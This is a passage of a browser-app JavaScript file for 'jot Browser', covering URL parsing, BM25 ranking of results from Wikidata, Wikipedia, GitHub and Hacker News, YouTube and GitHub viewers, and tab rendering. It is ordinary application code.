    if (/^(jot:|vfs:|javascript:|data:|vbscript:|file:|https?:)/i.test(s) || s.startsWith('/home/')) {
      return { url: s, isSearch: false, query: '' };
    }
    if (/^[a-z0-9-]+(\.[a-z0-9-]+)+(\/.*)?$/i.test(s) && !/\s/.test(s)) {
      return { url: 'https://' + s, isSearch: false, query: '' };
    }
    return { url: 'jot://search?q=' + encodeURIComponent(s), isSearch: true, query: s };
  }

  const BROWSER_NO_IFRAME_HOSTS = new Set(['github.com', 'news.ycombinator.com', 'x.com', 'twitter.com', 'reddit.com', 'www.reddit.com', 'google.com', 'www.google.com', 'www.youtube.com', 'youtube.com']);

  const SITE_DIRECTORY = [
    { keys: ['youtube', 'yt', 'ユーチューブ', '動画'], badge: 'yt', tag: 'VIDEO', title: 'YouTube', desc: 'Watch videos directly in jot Browser (paste any YouTube URL/ID) or search YouTube.', url: 'https://www.youtube.com', extOnly: false },
    { keys: ['github', 'git', 'ギットハブ'], badge: 'gh', tag: 'CODE', title: 'GitHub — WebAssembly/spec', desc: 'Browse public GitHub repositories, source trees & READMEs directly in jot Browser.', url: 'https://github.com/WebAssembly/spec', mode: 'shield' },
    { keys: ['wikipedia', 'wiki', 'ウィキペディア'], badge: 'wiki', tag: 'ENCYCLOPEDIA', title: 'Wikipedia (日本語)', desc: 'Free online encyclopedia — opens directly in Live view with optional Wasm Shield reader.', url: 'https://ja.wikipedia.org/wiki/WebAssembly', mode: 'live' },
    { keys: ['openstreetmap', 'map', '地図', 'マップ'], badge: 'wiki', tag: 'MAP', title: 'OpenStreetMap Live', desc: 'Interactive world map running inside a sandboxed Live frame.', url: 'https://www.openstreetmap.org/export/embed.html?bbox=139.68%2C35.65%2C139.79%2C35.72&layer=mapnik', mode: 'live' },
    { keys: ['hacker news', 'hn', 'ニュース'], badge: '', tag: 'TECH NEWS', title: 'Hacker News — Top Stories', desc: 'Live tech news feed with zero tracking scripts.', url: 'https://news.ycombinator.com', mode: 'shield' },
    { keys: ['mdn', 'javascript', 'html', 'css', 'wasm', 'webassembly'], badge: 'wiki', tag: 'DOCS', title: 'MDN Web Docs', desc: 'Web technology reference for developers.', url: 'https://developer.mozilla.org/en-US/docs/WebAssembly', mode: 'shield' },
    { keys: ['qiita', 'zenn', '技術記事'], badge: 'gh', tag: 'DEV', title: 'Zenn / Qiita', desc: 'Japanese software engineering articles.', url: 'https://zenn.dev', extOnly: true },
  ];

  function extractYouTubeStartSec(rawUrl) {
    try {
      const u = new URL(rawUrl);
      const t = u.searchParams.get('t') || u.searchParams.get('start') || '';
      if (!t) return 0;
      if (/^\d+$/.test(t)) return Number(t);
      let sec = 0;
      const hm = t.match(/(\d+)h/i), mm = t.match(/(\d+)m/i), sm = t.match(/(\d+)s/i);
      if (hm) sec += Number(hm[1]) * 3600;
      if (mm) sec += Number(mm[1]) * 60;
      if (sm) sec += Number(sm[1]);
      return sec;
    } catch { return 0; }
  }

  // ---- Federated Okapi BM25 + Multi-Signal Search Ranking Engine ----------------------------------------------
  function tokenizeSearchText(str) {
    const norm = String(str || '').normalize('NFKC').toLowerCase();
    const out = [];
    const wordRe = /[a-z0-9_+#.-]+|[\u3040-\u309f\u30a0-\u30ff\u4e00-\u9faf]+/g;
    let m;
    while ((m = wordRe.exec(norm)) !== null) {
      const w = m[0];
      out.push(w);
      // Add CJK bigrams for Japanese/Chinese substring recall
      if (/[\u3040-\u30ff\u4e00-\u9faf]/.test(w) && w.length >= 2) {
        for (let i = 0; i < w.length - 1; i++) out.push(w.slice(i, i + 2));
      }
    }
    return out;
  }

  function canonicalUrlKey(raw) {
    try {
      const u = new URL(raw);
      return (u.hostname.replace(/^www\./, '').toLowerCase() + u.pathname.replace(/\/+$/, '') + u.search).toLowerCase();
    } catch { return String(raw || '').trim().toLowerCase(); }
  }

  function rankSearchResults(query, rawDocs) {
    const qNorm = String(query || '').normalize('NFKC').toLowerCase().trim();
    const qTerms = Array.from(new Set(tokenizeSearchText(qNorm))).filter(t => t.length >= 1);

    // 1. Deduplicate by canonical URL & accumulate multi-source consensus
    const byKey = new Map();
    for (const d of rawDocs) {
      if (!d || !d.url || !/^https?:\/\//i.test(d.url)) continue;
      const key = canonicalUrlKey(d.url);
      const prev = byKey.get(key);
      if (!prev) {
        byKey.set(key, { ...d, sources: new Set([d.source || 'web']) });
      } else {
        prev.sources.add(d.source || 'web');
        if ((d.desc || '').length > (prev.desc || '').length) prev.desc = d.desc;
        if ((d.authority || 0) > (prev.authority || 0)) { prev.authority = d.authority; prev.badge = d.badge || prev.badge; prev.tag = d.tag || prev.tag; }
      }
    }
    const docs = Array.from(byKey.values());
    if (!docs.length) return [];

    // 2. Build field token lists + IDF across candidate corpus (Okapi BM25)
    const N = docs.length;
    const prepared = docs.map(d => {
      let host = '';
      try { host = new URL(d.url).hostname.replace(/^www\./, '').toLowerCase(); } catch {}
      const tToks = tokenizeSearchText(d.title || '');
      const uToks = tokenizeSearchText(host + ' ' + d.url);
      const sToks = tokenizeSearchText(d.desc || '');
      const allSet = new Set([...tToks, ...uToks, ...sToks]);
      return { d, host, tToks, uToks, sToks, allSet };
    });
    const df = new Map();
    for (const t of qTerms) {
      let c = 0;
      for (const p of prepared) if (p.allSet.has(t)) c++;
      df.set(t, c);
    }
    const avgT = Math.max(1, prepared.reduce((a, p) => a + p.tToks.length, 0) / N);
    const avgU = Math.max(1, prepared.reduce((a, p) => a + p.uToks.length, 0) / N);
    const avgS = Math.max(1, prepared.reduce((a, p) => a + p.sToks.length, 0) / N);
    const k1 = 1.2, b = 0.75;
    const bm25Field = (toks, avgLen, term, idf) => {
      let tf = 0;
      for (let i = 0; i < toks.length; i++) if (toks[i] === term) tf++;
      if (!tf) return 0;
      return idf * ((tf * (k1 + 1)) / (tf + k1 * (1 - b + b * (toks.length / avgLen))));
    };

    // 3. Score each candidate: BM25F + exact-phrase/domain boost + authority prior + consensus
    for (const p of prepared) {
      let bm25 = 0;
      for (const t of qTerms) {
        const n_q = df.get(t) || 0;
        const idf = Math.log(1 + (N - n_q + 0.5) / (n_q + 0.5));
        bm25 += 3.0 * bm25Field(p.tToks, avgT, t, idf);
        bm25 += 2.2 * bm25Field(p.uToks, avgU, t, idf);
        bm25 += 1.0 * bm25Field(p.sToks, avgS, t, idf);
      }
      const titleLow = (p.d.title || '').normalize('NFKC').toLowerCase();
      if (qNorm && titleLow === qNorm) bm25 *= 1.85;
      else if (qNorm && titleLow.includes(qNorm)) bm25 *= 1.35;
      if (qNorm && p.host && (p.host === qNorm + '.com' || p.host.startsWith(qNorm + '.'))) bm25 += 5.5;
      const consensus = (p.d.sources.size - 1) * 1.6;
      const prior = Number(p.d.authority || 0);
      p.d.score = Number((bm25 + consensus + prior).toFixed(2));
      p.d.domain = p.host;
    }
    docs.sort((a, b) => b.score - a.score);
    return docs.slice(0, 14);
  }

  async function fetchWikidataOfficialSites(q, lang) {
    try {
      const sUrl = 'https://www.wikidata.org/w/api.php?action=wbsearchentities&origin=*&format=json&limit=3&language=' + lang + '&uselang=' + lang + '&search=' + encodeURIComponent(q);
      const sData = await fetch(sUrl).then(r => r.ok ? r.json() : null);
      const hits = (sData && Array.isArray(sData.search)) ? sData.search : [];
      if (!hits.length) return [];
      const ids = hits.map(h => h.id).join('|');
      const eUrl = 'https://www.wikidata.org/w/api.php?action=wbgetentities&origin=*&format=json&props=claims|labels|descriptions&languages=' + lang + '|en&ids=' + encodeURIComponent(ids);
      const eData = await fetch(eUrl).then(r => r.ok ? r.json() : null);
      const ents = (eData && eData.entities) || {};
      const out = [];
      for (const h of hits) {
        const ent = ents[h.id];
        const p856 = ent && ent.claims && ent.claims.P856;
        const officialUrl = p856 && p856[0] && p856[0].mainsnak && p856[0].mainsnak.datavalue && p856[0].mainsnak.datavalue.value;
        if (officialUrl && /^https?:\/\//i.test(officialUrl)) {
          const isYt = /youtube\.com/i.test(officialUrl);
          out.push({
            source: 'wikidata',
            badge: isYt ? 'yt' : '',
            tag: isYt ? 'OFFICIAL · VIDEO' : 'OFFICIAL SITE',
            title: h.label || q,
            desc: h.description || ('Official website for ' + (h.label || q)),
            url: officialUrl,
            authority: 7.5,
          });
        }
      }
      return out;
    } catch { return []; }
  }

  function renderHighlightedSnippet(parent, text, query) {
    const terms = Array.from(new Set(tokenizeSearchText(query))).filter(t => t.length >= 2).slice(0, 6);
    const s = String(text || '');
    if (!terms.length || !s) { parent.textContent = s; return; }
    const esc = terms.map(t => t.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')).sort((a, b) => b.length - a.length);
    const re = new RegExp('(' + esc.join('|') + ')', 'ig');
    let last = 0, m;
    while ((m = re.exec(s)) !== null) {
      if (m.index > last) parent.appendChild(document.createTextNode(s.slice(last, m.index)));
      const mk = document.createElement('mark'); mk.textContent = m[0]; parent.appendChild(mk);
      last = re.lastIndex;
    }
    if (last < s.length) parent.appendChild(document.createTextNode(s.slice(last)));
  }

  const YT_CATEGORIES = [
    { id: 'featured', label: 'Featured', q: 'webassembly' },
    { id: 'music',    label: 'Music & Lo-Fi', q: 'synthwave' },
    { id: 'gamedev',  label: 'Game Dev & 3D', q: 'game engine' },
    { id: 'systems',  label: 'Systems & OS', q: 'operating system' },
    { id: 'science',  label: 'AI & Science', q: 'physics' },
    { id: 'history',  label: '⏱ History', q: '' },
    { id: 'saved',    label: '★ Saved', q: '' },
  ];

  async function resolveYouTubeMeta(videoId) {
    try {
      const r = await fetch('https://noembed.com/embed?url=' + encodeURIComponent('https://www.youtube.com/watch?v=' + videoId));
      if (!r.ok) return null;
      const d = await r.json();
      if (d && d.title) return { id: videoId, title: d.title, author: d.author_name || 'YouTube' };
    } catch {}
    return null;
  }

  function recordYtHistory(video) {
    if (!video || !video.id) return;
    ytHistory = [{ id: video.id, title: video.title || ('YouTube · ' + video.id), author: video.author || 'YouTube', ts: Date.now() }, ...ytHistory.filter(v => v.id !== video.id)].slice(0, 24);
    if (lastVaultInfo.verified) saveVault(true).catch(() => {});
  }

  async function searchYouTubeVideos(query) {
    const q = String(query || '').trim();
    if (!q) return [];
    let apiKey = '';
    try { apiKey = (sessionStorage.getItem('jot_os_yt_api_key') || '').trim(); } catch {}
    if (apiKey) {
      try {
        const u = 'https://www.googleapis.com/youtube/v3/search?part=snippet&type=video&maxResults=12&q=' + encodeURIComponent(q) + '&key=' + encodeURIComponent(apiKey);
        const r = await fetch(u);
        if (r.ok) {
          const d = await r.json();
          if (Array.isArray(d.items) && d.items.length) {
            return d.items.map(it => ({
              id: it.id && it.id.videoId,
              title: (it.snippet && it.snippet.title) || 'Video',
              author: (it.snippet && it.snippet.channelTitle) || 'YouTube',
              meta: 'YouTube Data API',
            })).filter(v => v.id);
          }
        }
      } catch {}
    }
    // 0-API-key CORS YouTube video discovery via HN Algolia + BM25 ordering
    try {
      const u = 'https://hn.algolia.com/api/v1/search?hitsPerPage=30&query=' + encodeURIComponent('youtube.com/watch ' + q);
      const d = await fetch(u).then(r => r.ok ? r.json() : null);
      const seen = new Set();
      const out = [];
      for (const h of ((d && d.hits) || [])) {
        const vid = extractYouTubeId(h.url || '');
        if (!vid || seen.has(vid)) continue;
        seen.add(vid);
        out.push({
          id: vid,
          title: h.title || ('YouTube · ' + vid),
          author: (h.points || 0) + ' pts · HN Curated',
          meta: (h.num_comments || 0) + ' comments',
        });
        if (out.length >= 12) break;
      }
      return out;
    } catch { return []; }
  }

  function extractYouTubeId(rawUrl) {
    try {
      const u = new URL(rawUrl);
      const h = u.hostname.replace(/^www\./, '').toLowerCase();
      if (h === 'youtu.be') return u.pathname.slice(1).split('/')[0] || '';
      if (h === 'youtube.com' || h === 'm.youtube.com' || h === 'youtube-nocookie.com') {
        if (u.pathname === '/watch') return u.searchParams.get('v') || '';
        const m = u.pathname.match(/^\/(embed|shorts|live)\/([a-zA-Z0-9_-]{6,})/);
        if (m) return m[2];
      }
    } catch {}
    return '';
  }

  function cleanShieldMarkdown(text) {
    return String(text || '')
      .replace(/\r\n/g, '\n')
      .split('\n')
      .map(l => l.trimEnd())
      .filter(l => !/^[-•]\s*$/.test(l.trim()))
      .join('\n')
      .replace(/\n{3,}/g, '\n\n')
      .trim();
  }

  function defaultModeForUrl(url) {
    if (!url || url.startsWith('jot://') || url.startsWith('/home/')) return 'shield';
    if (extractYouTubeId(url)) return 'live';
    try {
      const h = new URL(url).hostname.toLowerCase();
      if (BROWSER_NO_IFRAME_HOSTS.has(h)) return 'shield';
      return 'live';
    } catch {
      return 'shield';
    }
  }

  function createBrowserTab(url = 'jot://home', mode = '') {
    const tab = {
      id: ++browserTabSeq,
      url,
      mode: mode || defaultModeForUrl(url),
      title: url === 'jot://home' ? 'Start Page' : url,
      icon: '🌐',
      history: [],
      histIdx: -1,
      loading: false,
      shieldStat: null,
      content: null,
    };
    browserTabs.push(tab);
    activeBrowserTabId = tab.id;
    return tab;
  }

  function activeBrowserTab() {
    return browserTabs.find(t => t.id === activeBrowserTabId) || browserTabs[0] || null;
  }

  async function navigateBrowserTab(tab, rawInput, pushHist = true, forceMode = '') {
    if (!tab) return;
    const norm = normalizeBrowserInput(rawInput);
    const url = norm.url;
    tab.url = url;
    tab.mode = forceMode || defaultModeForUrl(url);
    if (pushHist) {
      tab.history = tab.history.slice(0, tab.histIdx + 1);
      tab.history.push(url);
      tab.histIdx = tab.history.length - 1;
    }
    tab.loading = true;
    renderBrowserChrome();

    let shield = null;
    try { shield = await ensureWebShield(); } catch (e) {
      tab.loading = false;
      tab.content = { kind: 'error', title: 'Web Shield unavailable', message: e.message };
      renderBrowserWindow();
      return;
    }

    const policy = shield.checkUrl(url);
    if (policy.blocked) {
      tab.loading = false;
      tab.icon = '🛑';
      tab.title = 'Blocked by Shield';
      tab.shieldStat = { blocked: true, text: '🛑 BLOCKED · ' + policy.kind + ' · ' + policy.execUs + ' us' };
      tab.content = { kind: 'blocked', url, policy };
      renderBrowserWindow();
      return;
    }

    if (url === 'jot://home') {
      tab.loading = false;
      tab.icon = '⌂';
      tab.title = 'Start Page';
      tab.shieldStat = { blocked: false, text: '🛡 Shield Active · ' + shield.bytes + ' B · ' + policy.execUs + ' us' };
      tab.content = { kind: 'home' };
      renderBrowserWindow();
      return;
    }
    if (url === 'jot://shield') {
      tab.loading = false;
      tab.icon = '🛡';
      tab.title = 'Wasm Shield Lab';
      tab.shieldStat = { blocked: false, text: '🛡 JOT-WASM-CERT/1 · zero_alloc' };
      tab.content = { kind: 'shield_lab' };
      renderBrowserWindow();
      return;
    }
    if (url.startsWith('jot://vfs/') || url.startsWith('/home/')) {
      const vpath = url.startsWith('jot://vfs/') ? '/' + url.slice('jot://vfs/'.length).replace(/^\/+/, '') : url;
      const raw = vfsRead(vpath);
      tab.loading = false;
      if (raw === null) {
        tab.icon = '⚠';
        tab.title = 'Not found';
        tab.content = { kind: 'error', title: 'Local file not found', message: vpath };
      } else if (/\.html?$/i.test(vpath)) {
        const res = shield.sanitizeHtml(raw);
        tab.icon = '📄';
        tab.title = res.title || vpath.split('/').pop();
        tab.shieldStat = { blocked: false, text: '🛡 ' + res.scriptsStripped + ' scripts stripped · ' + res.execUs + ' us' };
        tab.content = { kind: tab.mode === 'live' ? 'local_live' : 'reader', url, vpath, rawHtml: raw, title: tab.title, text: cleanShieldMarkdown(res.cleanText), stats: res };
      } else {
        tab.icon = '▤';
        tab.title = vpath.split('/').pop();
        tab.shieldStat = { blocked: false, text: '🛡 Local VFS · ' + policy.execUs + ' us' };
        tab.content = { kind: 'reader', url, vpath, title: tab.title, text: raw, stats: { bytesIn: raw.length, bytesOut: raw.length, scriptsStripped: 0, embedsStripped: 0, handlersStripped: 0, tagsSeen: 0, execUs: policy.execUs } };
      }
      renderBrowserWindow();
      return;
    }
    if (url.startsWith('jot://search?q=')) {
      const q = decodeURIComponent(url.slice('jot://search?q='.length));
      const ql = q.toLowerCase();
      tab.icon = '🔍';
      tab.title = 'Search: ' + q;
      const lang = /[\u3040-\u30ff\u4e00-\u9faf]/.test(q) ? 'ja' : 'en';
      const rawDocs = [];
      for (const s of SITE_DIRECTORY) {
        if (s.keys.some(k => ql.includes(k) || k.includes(ql))) {
          rawDocs.push({ source: 'dir', badge: s.badge, tag: s.tag, title: s.title, desc: s.desc, url: s.url, mode: s.mode || '', extOnly: !!s.extOnly, authority: 6.0 });
        }
      }
      const [wdOfficial, ddgRes, hnRes, ghRes, wikiRes] = await Promise.all([
        fetchWikidataOfficialSites(q, lang),
        fetch('https://api.duckduckgo.com/?q=' + encodeURIComponent(q) + '&format=json&no_html=1&skip_disambig=1').then(r => r.ok ? r.json() : null).catch(() => null),
        fetch('https://hn.algolia.com/api/v1/search?hitsPerPage=6&query=' + encodeURIComponent(q)).then(r => r.ok ? r.json() : null).catch(() => null),
        fetch('https://api.github.com/search/repositories?q=' + encodeURIComponent(q) + '&per_page=5').then(r => r.ok ? r.json() : null).catch(() => null),
        fetch('https://' + lang + '.wikipedia.org/w/api.php?action=query&list=search&srlimit=6&format=json&origin=*&srsearch=' + encodeURIComponent(q)).then(r => r.ok ? r.json() : null).catch(() => null),
      ]);
      for (const o of wdOfficial) rawDocs.push(o);
      if (ddgRes && ddgRes.AbstractURL && ddgRes.AbstractText) {
        rawDocs.push({ source: 'ddg', badge: '', tag: 'INSTANT', title: ddgRes.Heading || q, desc: ddgRes.AbstractText.slice(0, 240), url: ddgRes.AbstractURL, authority: 2.5 });
      }
      if (hnRes && Array.isArray(hnRes.hits)) {
        for (const h of hnRes.hits) {
          if (!h.url || !h.title) continue;
          const pts = h.points || 0;
          rawDocs.push({
            source: 'hn', badge: '', tag: 'WEB · ' + pts + ' PTS',
            title: h.title,
            desc: 'Web article · ' + pts + ' points · ' + (h.num_comments || 0) + ' comments',
            url: h.url,
            authority: Math.min(3.5, Math.log1p(pts) * 0.45),
          });
        }
      }
      if (ghRes && Array.isArray(ghRes.items)) {
        for (const repo of ghRes.items) {
          const stars = repo.stargazers_count || 0;
          rawDocs.push({
            source: 'github', badge: 'gh', tag: 'GITHUB ★' + stars,
            title: repo.full_name,
            desc: (repo.description || 'GitHub Repository') + (repo.language ? ' · ' + repo.language : ''),
            url: repo.html_url, mode: 'shield',
            authority: Math.min(4.2, Math.log1p(stars) * 0.35),
          });
        }
      }
      if (wikiRes && wikiRes.query && Array.isArray(wikiRes.query.search)) {
        for (const w of wikiRes.query.search) {
          const snip = String(w.snippet || '').replace(/<[^>]+>/g, '').replace(/&quot;/g, '"').replace(/&amp;/g, '&');
          rawDocs.push({
            source: 'wiki', badge: 'wiki', tag: 'WIKIPEDIA',
            title: w.title,
            desc: snip ? (snip + '…') : 'Wikipedia article',
            url: 'https://' + lang + '.wikipedia.org/wiki/' + encodeURIComponent(w.title.replace(/ /g, '_')),
            mode: 'live',
            authority: 1.4,
          });
        }
      }
      const items = rankSearchResults(q, rawDocs);
      tab.loading = false;
      tab.shieldStat = { blocked: false, text: '🛡 BM25 Search · ' + items.length + ' ranked · 0 scripts · ' + policy.execUs + ' us' };
      tab.content = { kind: 'search', query: q, lang, items };
      renderBrowserWindow();
      return;
    }

    // Special rich handling for YouTube & GitHub regardless of Live/Shield toggle (avoids X-Frame-Options: DENY!)
    let uObj = null;
    try { uObj = new URL(url); } catch {}
    const ytId = extractYouTubeId(url);
    if (ytId) {
      const startSec = extractYouTubeStartSec(url);
      const meta = await resolveYouTubeMeta(ytId);
      const video = { id: ytId, title: (meta && meta.title) || ('YouTube · ' + ytId), author: (meta && meta.author) || 'YouTube', startSec };
      recordYtHistory(video);
      const related = await searchYouTubeVideos((meta && meta.title) ? meta.title.split(/\s+/).slice(0, 3).join(' ') : 'webassembly');
      tab.loading = false;
      tab.mode = 'live';
      tab.icon = '▶';
      tab.title = video.title;
      tab.shieldStat = { blocked: false, text: '▶ YouTube Player' + (startSec > 0 ? (' @' + startSec + 's') : '') + ' · URL verified' };
      tab.content = { kind: 'youtube_portal', url, activeVideo: video, activeCat: 'featured', query: '', videos: related };
      renderBrowserWindow();
      return;
    }
    if (uObj && (uObj.hostname === 'www.youtube.com' || uObj.hostname === 'youtube.com')) {
      const qParam = uObj.searchParams.get('search_query') || '';
      const videos = await searchYouTubeVideos(qParam || YT_CATEGORIES[0].q);
      tab.loading = false;
      tab.mode = 'shield';
      tab.icon = '▶';
      tab.title = qParam ? ('YouTube: ' + qParam) : 'YouTube';
      tab.shieldStat = { blocked: false, text: '▶ YouTube Hub · ' + videos.length + ' videos · 0 scripts' };
      tab.content = { kind: 'youtube_portal', url, activeVideo: null, activeCat: qParam ? '' : 'featured', query: qParam, videos };
      renderBrowserWindow();
      return;
    }

    // GitHub native API viewer (works cleanly despite GitHub X-Frame-Options: DENY!)
    if (uObj && uObj.hostname === 'github.com') {
      const segs = uObj.pathname.split('/').filter(Boolean);
      if (segs.length >= 2) {
        const owner = segs[0], repo = segs[1];
        const isBlob = segs[2] === 'blob' && segs.length >= 5;
        const isTree = segs[2] === 'tree' && segs.length >= 4;
        const branch = (isBlob || isTree) ? segs[3] : '';
        const subPath = (isBlob || isTree) ? segs.slice(4).join('/') : '';
        tab.mode = 'shield';
        try {
          if (isBlob) {
            const rawResp = await fetch('https://api.github.com/repos/' + owner + '/' + repo + '/contents/' + subPath + (branch ? ('?ref=' + encodeURIComponent(branch)) : ''), { headers: { Accept: 'application/vnd.github.raw+json' } });
            if (!rawResp.ok) throw new Error('GitHub HTTP ' + rawResp.status);
            const code = (await rawResp.text()).slice(0, 48000);
            tab.loading = false;
            tab.icon = '🐙';
            tab.title = subPath.split('/').pop() + ' · ' + repo;
            tab.shieldStat = { blocked: false, text: '🐙 GitHub File · 0 scripts · ' + policy.execUs + ' us' };
            tab.content = { kind: 'github_file', owner, repo, branch: branch || 'main', path: subPath, code, url };
            renderBrowserWindow();
            return;
          }
          const [meta, entries, rd] = await Promise.all([
            fetch('https://api.github.com/repos/' + owner + '/' + repo).then(r => r.ok ? r.json() : null),
            fetch('https://api.github.com/repos/' + owner + '/' + repo + '/contents/' + subPath + (branch ? ('?ref=' + encodeURIComponent(branch)) : '')).then(r => r.ok ? r.json() : []),
            subPath ? Promise.resolve('') : fetch('https://api.github.com/repos/' + owner + '/' + repo + '/readme', { headers: { Accept: 'application/vnd.github.raw+json' } }).then(r => r.ok ? r.text() : ''),
          ]);
          const defBranch = (meta && meta.default_branch) || branch || 'main';
          const list = Array.isArray(entries) ? entries.slice().sort((a, b) => (a.type === b.type ? a.name.localeCompare(b.name) : a.type === 'dir' ? -1 : 1)) : [];
          tab.loading = false;
          tab.icon = '🐙';
          tab.title = owner + '/' + repo + (subPath ? '/' + subPath : '');
          tab.shieldStat = { blocked: false, text: '🐙 GitHub Native Viewer · 0 scripts · ' + policy.execUs + ' us' };
          tab.content = { kind: 'github_repo', owner, repo, branch: defBranch, subPath, meta, entries: list, readme: (rd || '').slice(0, 24000), url };
          renderBrowserWindow();
          return;
        } catch (e) {
          tab.loading = false;
          tab.icon = '🐙';
          tab.title = owner + '/' + repo;
          tab.content = { kind: 'error', title: 'GitHub API limit or network error', message: e.message, fallbackUrl: url };
          renderBrowserWindow();
          return;
        }
      }
    }

    if (tab.mode === 'live') {
      tab.loading = false;
      tab.icon = '🌐';
      try { tab.title = uObj ? (uObj.hostname.includes('wikipedia') ? decodeURIComponent(uObj.pathname.replace(/^\/wiki\//, '')).replace(/_/g, ' ') : uObj.hostname) : url; } catch { tab.title = url; }
      tab.shieldStat = { blocked: false, text: '🌐 Live Frame · URL verified (' + policy.execUs + ' us)' };
      tab.content = { kind: 'live_iframe', url, externalUrl: url };
      renderBrowserWindow();
      return;
    }

    try {
      if (!uObj) throw new Error('Invalid URL');
      if (uObj.hostname === 'news.ycombinator.com') {
        const ids = await fetch('https://hacker-news.firebaseio.com/v0/topstories.json').then(r => r.json());
        const top = (Array.isArray(ids) ? ids.slice(0, 14) : []);
        const stories = await Promise.all(top.map(id => fetch('https://hacker-news.firebaseio.com/v0/item/' + id + '.json').then(r => r.json()).catch(() => null)));
        const items = stories.filter(Boolean).map(s => ({
          badge: '', tag: (s.score || 0) + ' PTS',
          title: s.title || '(untitled)',
          desc: 'by ' + (s.by || 'anon') + ' · ' + (s.descendants || 0) + ' comments',
          url: s.url || ('https://news.ycombinator.com/item?id=' + s.id),
        }));
        tab.loading = false;
        tab.icon = '📰';
        tab.title = 'Hacker News';
        tab.shieldStat = { blocked: false, text: '🛡 HN Live Feed · 0 scripts · ' + policy.execUs + ' us' };
        tab.content = { kind: 'feed', heading: 'Hacker News — Top Stories', sourceUrl: url, items };
        renderBrowserWindow();
        return;
      }
      const wikiM = uObj.hostname.match(/^([a-z-]+)\.wikipedia\.org$/i);
      if (wikiM && uObj.pathname.startsWith('/wiki/')) {
        const lang = wikiM[1], slug = uObj.pathname.slice('/wiki/'.length);
        const restUrl = 'https://' + lang + '.wikipedia.org/api/rest_v1/page/mobile-html/' + slug;
        let html = '';
        try {
          const r = await fetch(restUrl);
          if (r.ok) html = await r.text();
        } catch {}
        if (!html) {
          const sum = await fetch('https://' + lang + '.wikipedia.org/api/rest_v1/page/summary/' + slug).then(r => r.json());
          html = '<title>' + (sum.title || slug) + '</title><h1>' + (sum.title || slug) + '</h1><p>' + (sum.extract || '') + '</p>';
        }
        const res = shield.sanitizeHtml(html);
        tab.loading = false;
        tab.icon = '📖';
        tab.title = res.title || decodeURIComponent(slug).replace(/_/g, ' ');
        tab.shieldStat = { blocked: false, text: '🛡 ' + res.scriptsStripped + ' scr / ' + res.embedsStripped + ' emb stripped · ' + res.execUs + ' us' };
        tab.content = { kind: 'reader', url, title: tab.title, text: cleanShieldMarkdown(res.cleanText), stats: res };
        renderBrowserWindow();
        return;
      }
      const r = await fetch(url);
      if (!r.ok) throw new Error('HTTP ' + r.status);
      const rawHtml = await r.text();
      const res = shield.sanitizeHtml(rawHtml);
      tab.loading = false;
      tab.icon = '🛡';
      tab.title = res.title || uObj.hostname;
      tab.shieldStat = { blocked: false, text: '🛡 ' + res.scriptsStripped + ' scr / ' + res.handlersStripped + ' hnd stripped · ' + res.execUs + ' us' };
      tab.content = { kind: 'reader', url, title: tab.title, text: cleanShieldMarkdown(res.cleanText), stats: res };
      renderBrowserWindow();
    } catch (e) {
      tab.loading = false;
      tab.icon = '🌐';
      tab.title = url;
      tab.shieldStat = { blocked: false, text: '🛡 CORS restricted — use Live or ↗' };
      tab.content = { kind: 'cors_fallback', url, reason: e.message };
      renderBrowserWindow();
    }
  }

  function renderBrowserChrome() {
    const tabbar = $('br-tabbar');
    const tab = activeBrowserTab();
    if (tabbar) {
      const nodes = browserTabs.map(t => {
        const b = document.createElement('div');
        b.className = 'br-tab' + (t.id === activeBrowserTabId ? ' on' : '');
        const ic = document.createElement('span'); ic.textContent = t.loading ? '⏳' : t.icon;
        const tt = document.createElement('span'); tt.className = 'br-tab-t'; tt.textContent = t.title;
        const xb = document.createElement('button'); xb.type = 'button'; xb.className = 'br-tab-x'; xb.textContent = '×';
        xb.title = 'Close tab';
        xb.onclick = ev => {
          ev.stopPropagation();
          browserTabs = browserTabs.filter(x => x.id !== t.id);
          if (!browserTabs.length) {
            const nt = createBrowserTab('jot://home');
            navigateBrowserTab(nt, 'jot://home', true);
          } else if (activeBrowserTabId === t.id) {
            activeBrowserTabId = browserTabs[browserTabs.length - 1].id;
            renderBrowserWindow();
          } else {
            renderBrowserChrome();
          }
        };
        b.onclick = () => { activeBrowserTabId = t.id; renderBrowserWindow(); };
        b.append(ic, tt, xb);
        return b;
      });
      const addB = document.createElement('button');
      addB.type = 'button'; addB.className = 'br-tab-add'; addB.textContent = '+'; addB.title = 'New Tab';
      addB.onclick = () => {
        const nt = createBrowserTab('jot://home');
        navigateBrowserTab(nt, 'jot://home', true);
      };
      tabbar.replaceChildren(...nodes, addB);
    }
    if (!tab) return;
    if ($('br-url')) $('br-url').value = tab.url;
    if ($('br-back')) $('br-back').disabled = tab.histIdx <= 0;
    if ($('br-fwd')) $('br-fwd').disabled = tab.histIdx >= tab.history.length - 1;
    if ($('br-mode-shield')) $('br-mode-shield').classList.toggle('on', tab.mode === 'shield');
    if ($('br-mode-live')) $('br-mode-live').classList.toggle('on', tab.mode === 'live');
    const bmBtn = $('br-bm-add');
    if (bmBtn) bmBtn.classList.toggle('on', browserBookmarks.some(b => b.url === tab.url));
    const pill = $('br-shield-pill');
    if (pill) {
      pill.textContent = (tab.shieldStat && tab.shieldStat.text) || '🛡 Wasm Shield Ready';
      pill.classList.toggle('bad', !!(tab.shieldStat && tab.shieldStat.blocked));
    }
    const bmBar = $('br-bmarks');
    if (bmBar) {
      bmBar.replaceChildren(...browserBookmarks.map(bm => {
        const b = document.createElement('button');
        b.type = 'button'; b.className = 'br-bm';
        b.textContent = bm.title;
        b.title = bm.url;
        b.onclick = () => navigateBrowserTab(activeBrowserTab(), bm.url, true, bm.mode || '');
        return b;
      }));
    }
  }

  function renderBrowserWindow() {
    renderBrowserChrome();
    const view = $('br-view');
    const tab = activeBrowserTab();
    if (!view || !tab) return;
    const c = tab.content || { kind: 'home' };

    if (c.kind === 'home') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const hero = document.createElement('div');
      hero.className = 'br-hero';
      hero.innerHTML =
        '<div class="br-hero-title">🌐 jot Browser</div>' +
        '<div class="br-hero-sub">Every URL and reader page is screened by a formally verified pure-Wasm shield (<code>jot_browser_shield.wasm</code> · 0 scripts · 0 alloc · O(N) WCET).</div>';
      const sf = document.createElement('form');
      sf.className = 'br-search-box';
      sf.innerHTML = '<input type="text" placeholder="URL を入力、またはキーワード検索（日本語 / English）…"><button type="submit" class="primary xs">Go</button>';
      sf.onsubmit = ev => { ev.preventDefault(); const v = sf.querySelector('input').value.trim(); if (v) navigateBrowserTab(tab, v, true); };
      hero.appendChild(sf);
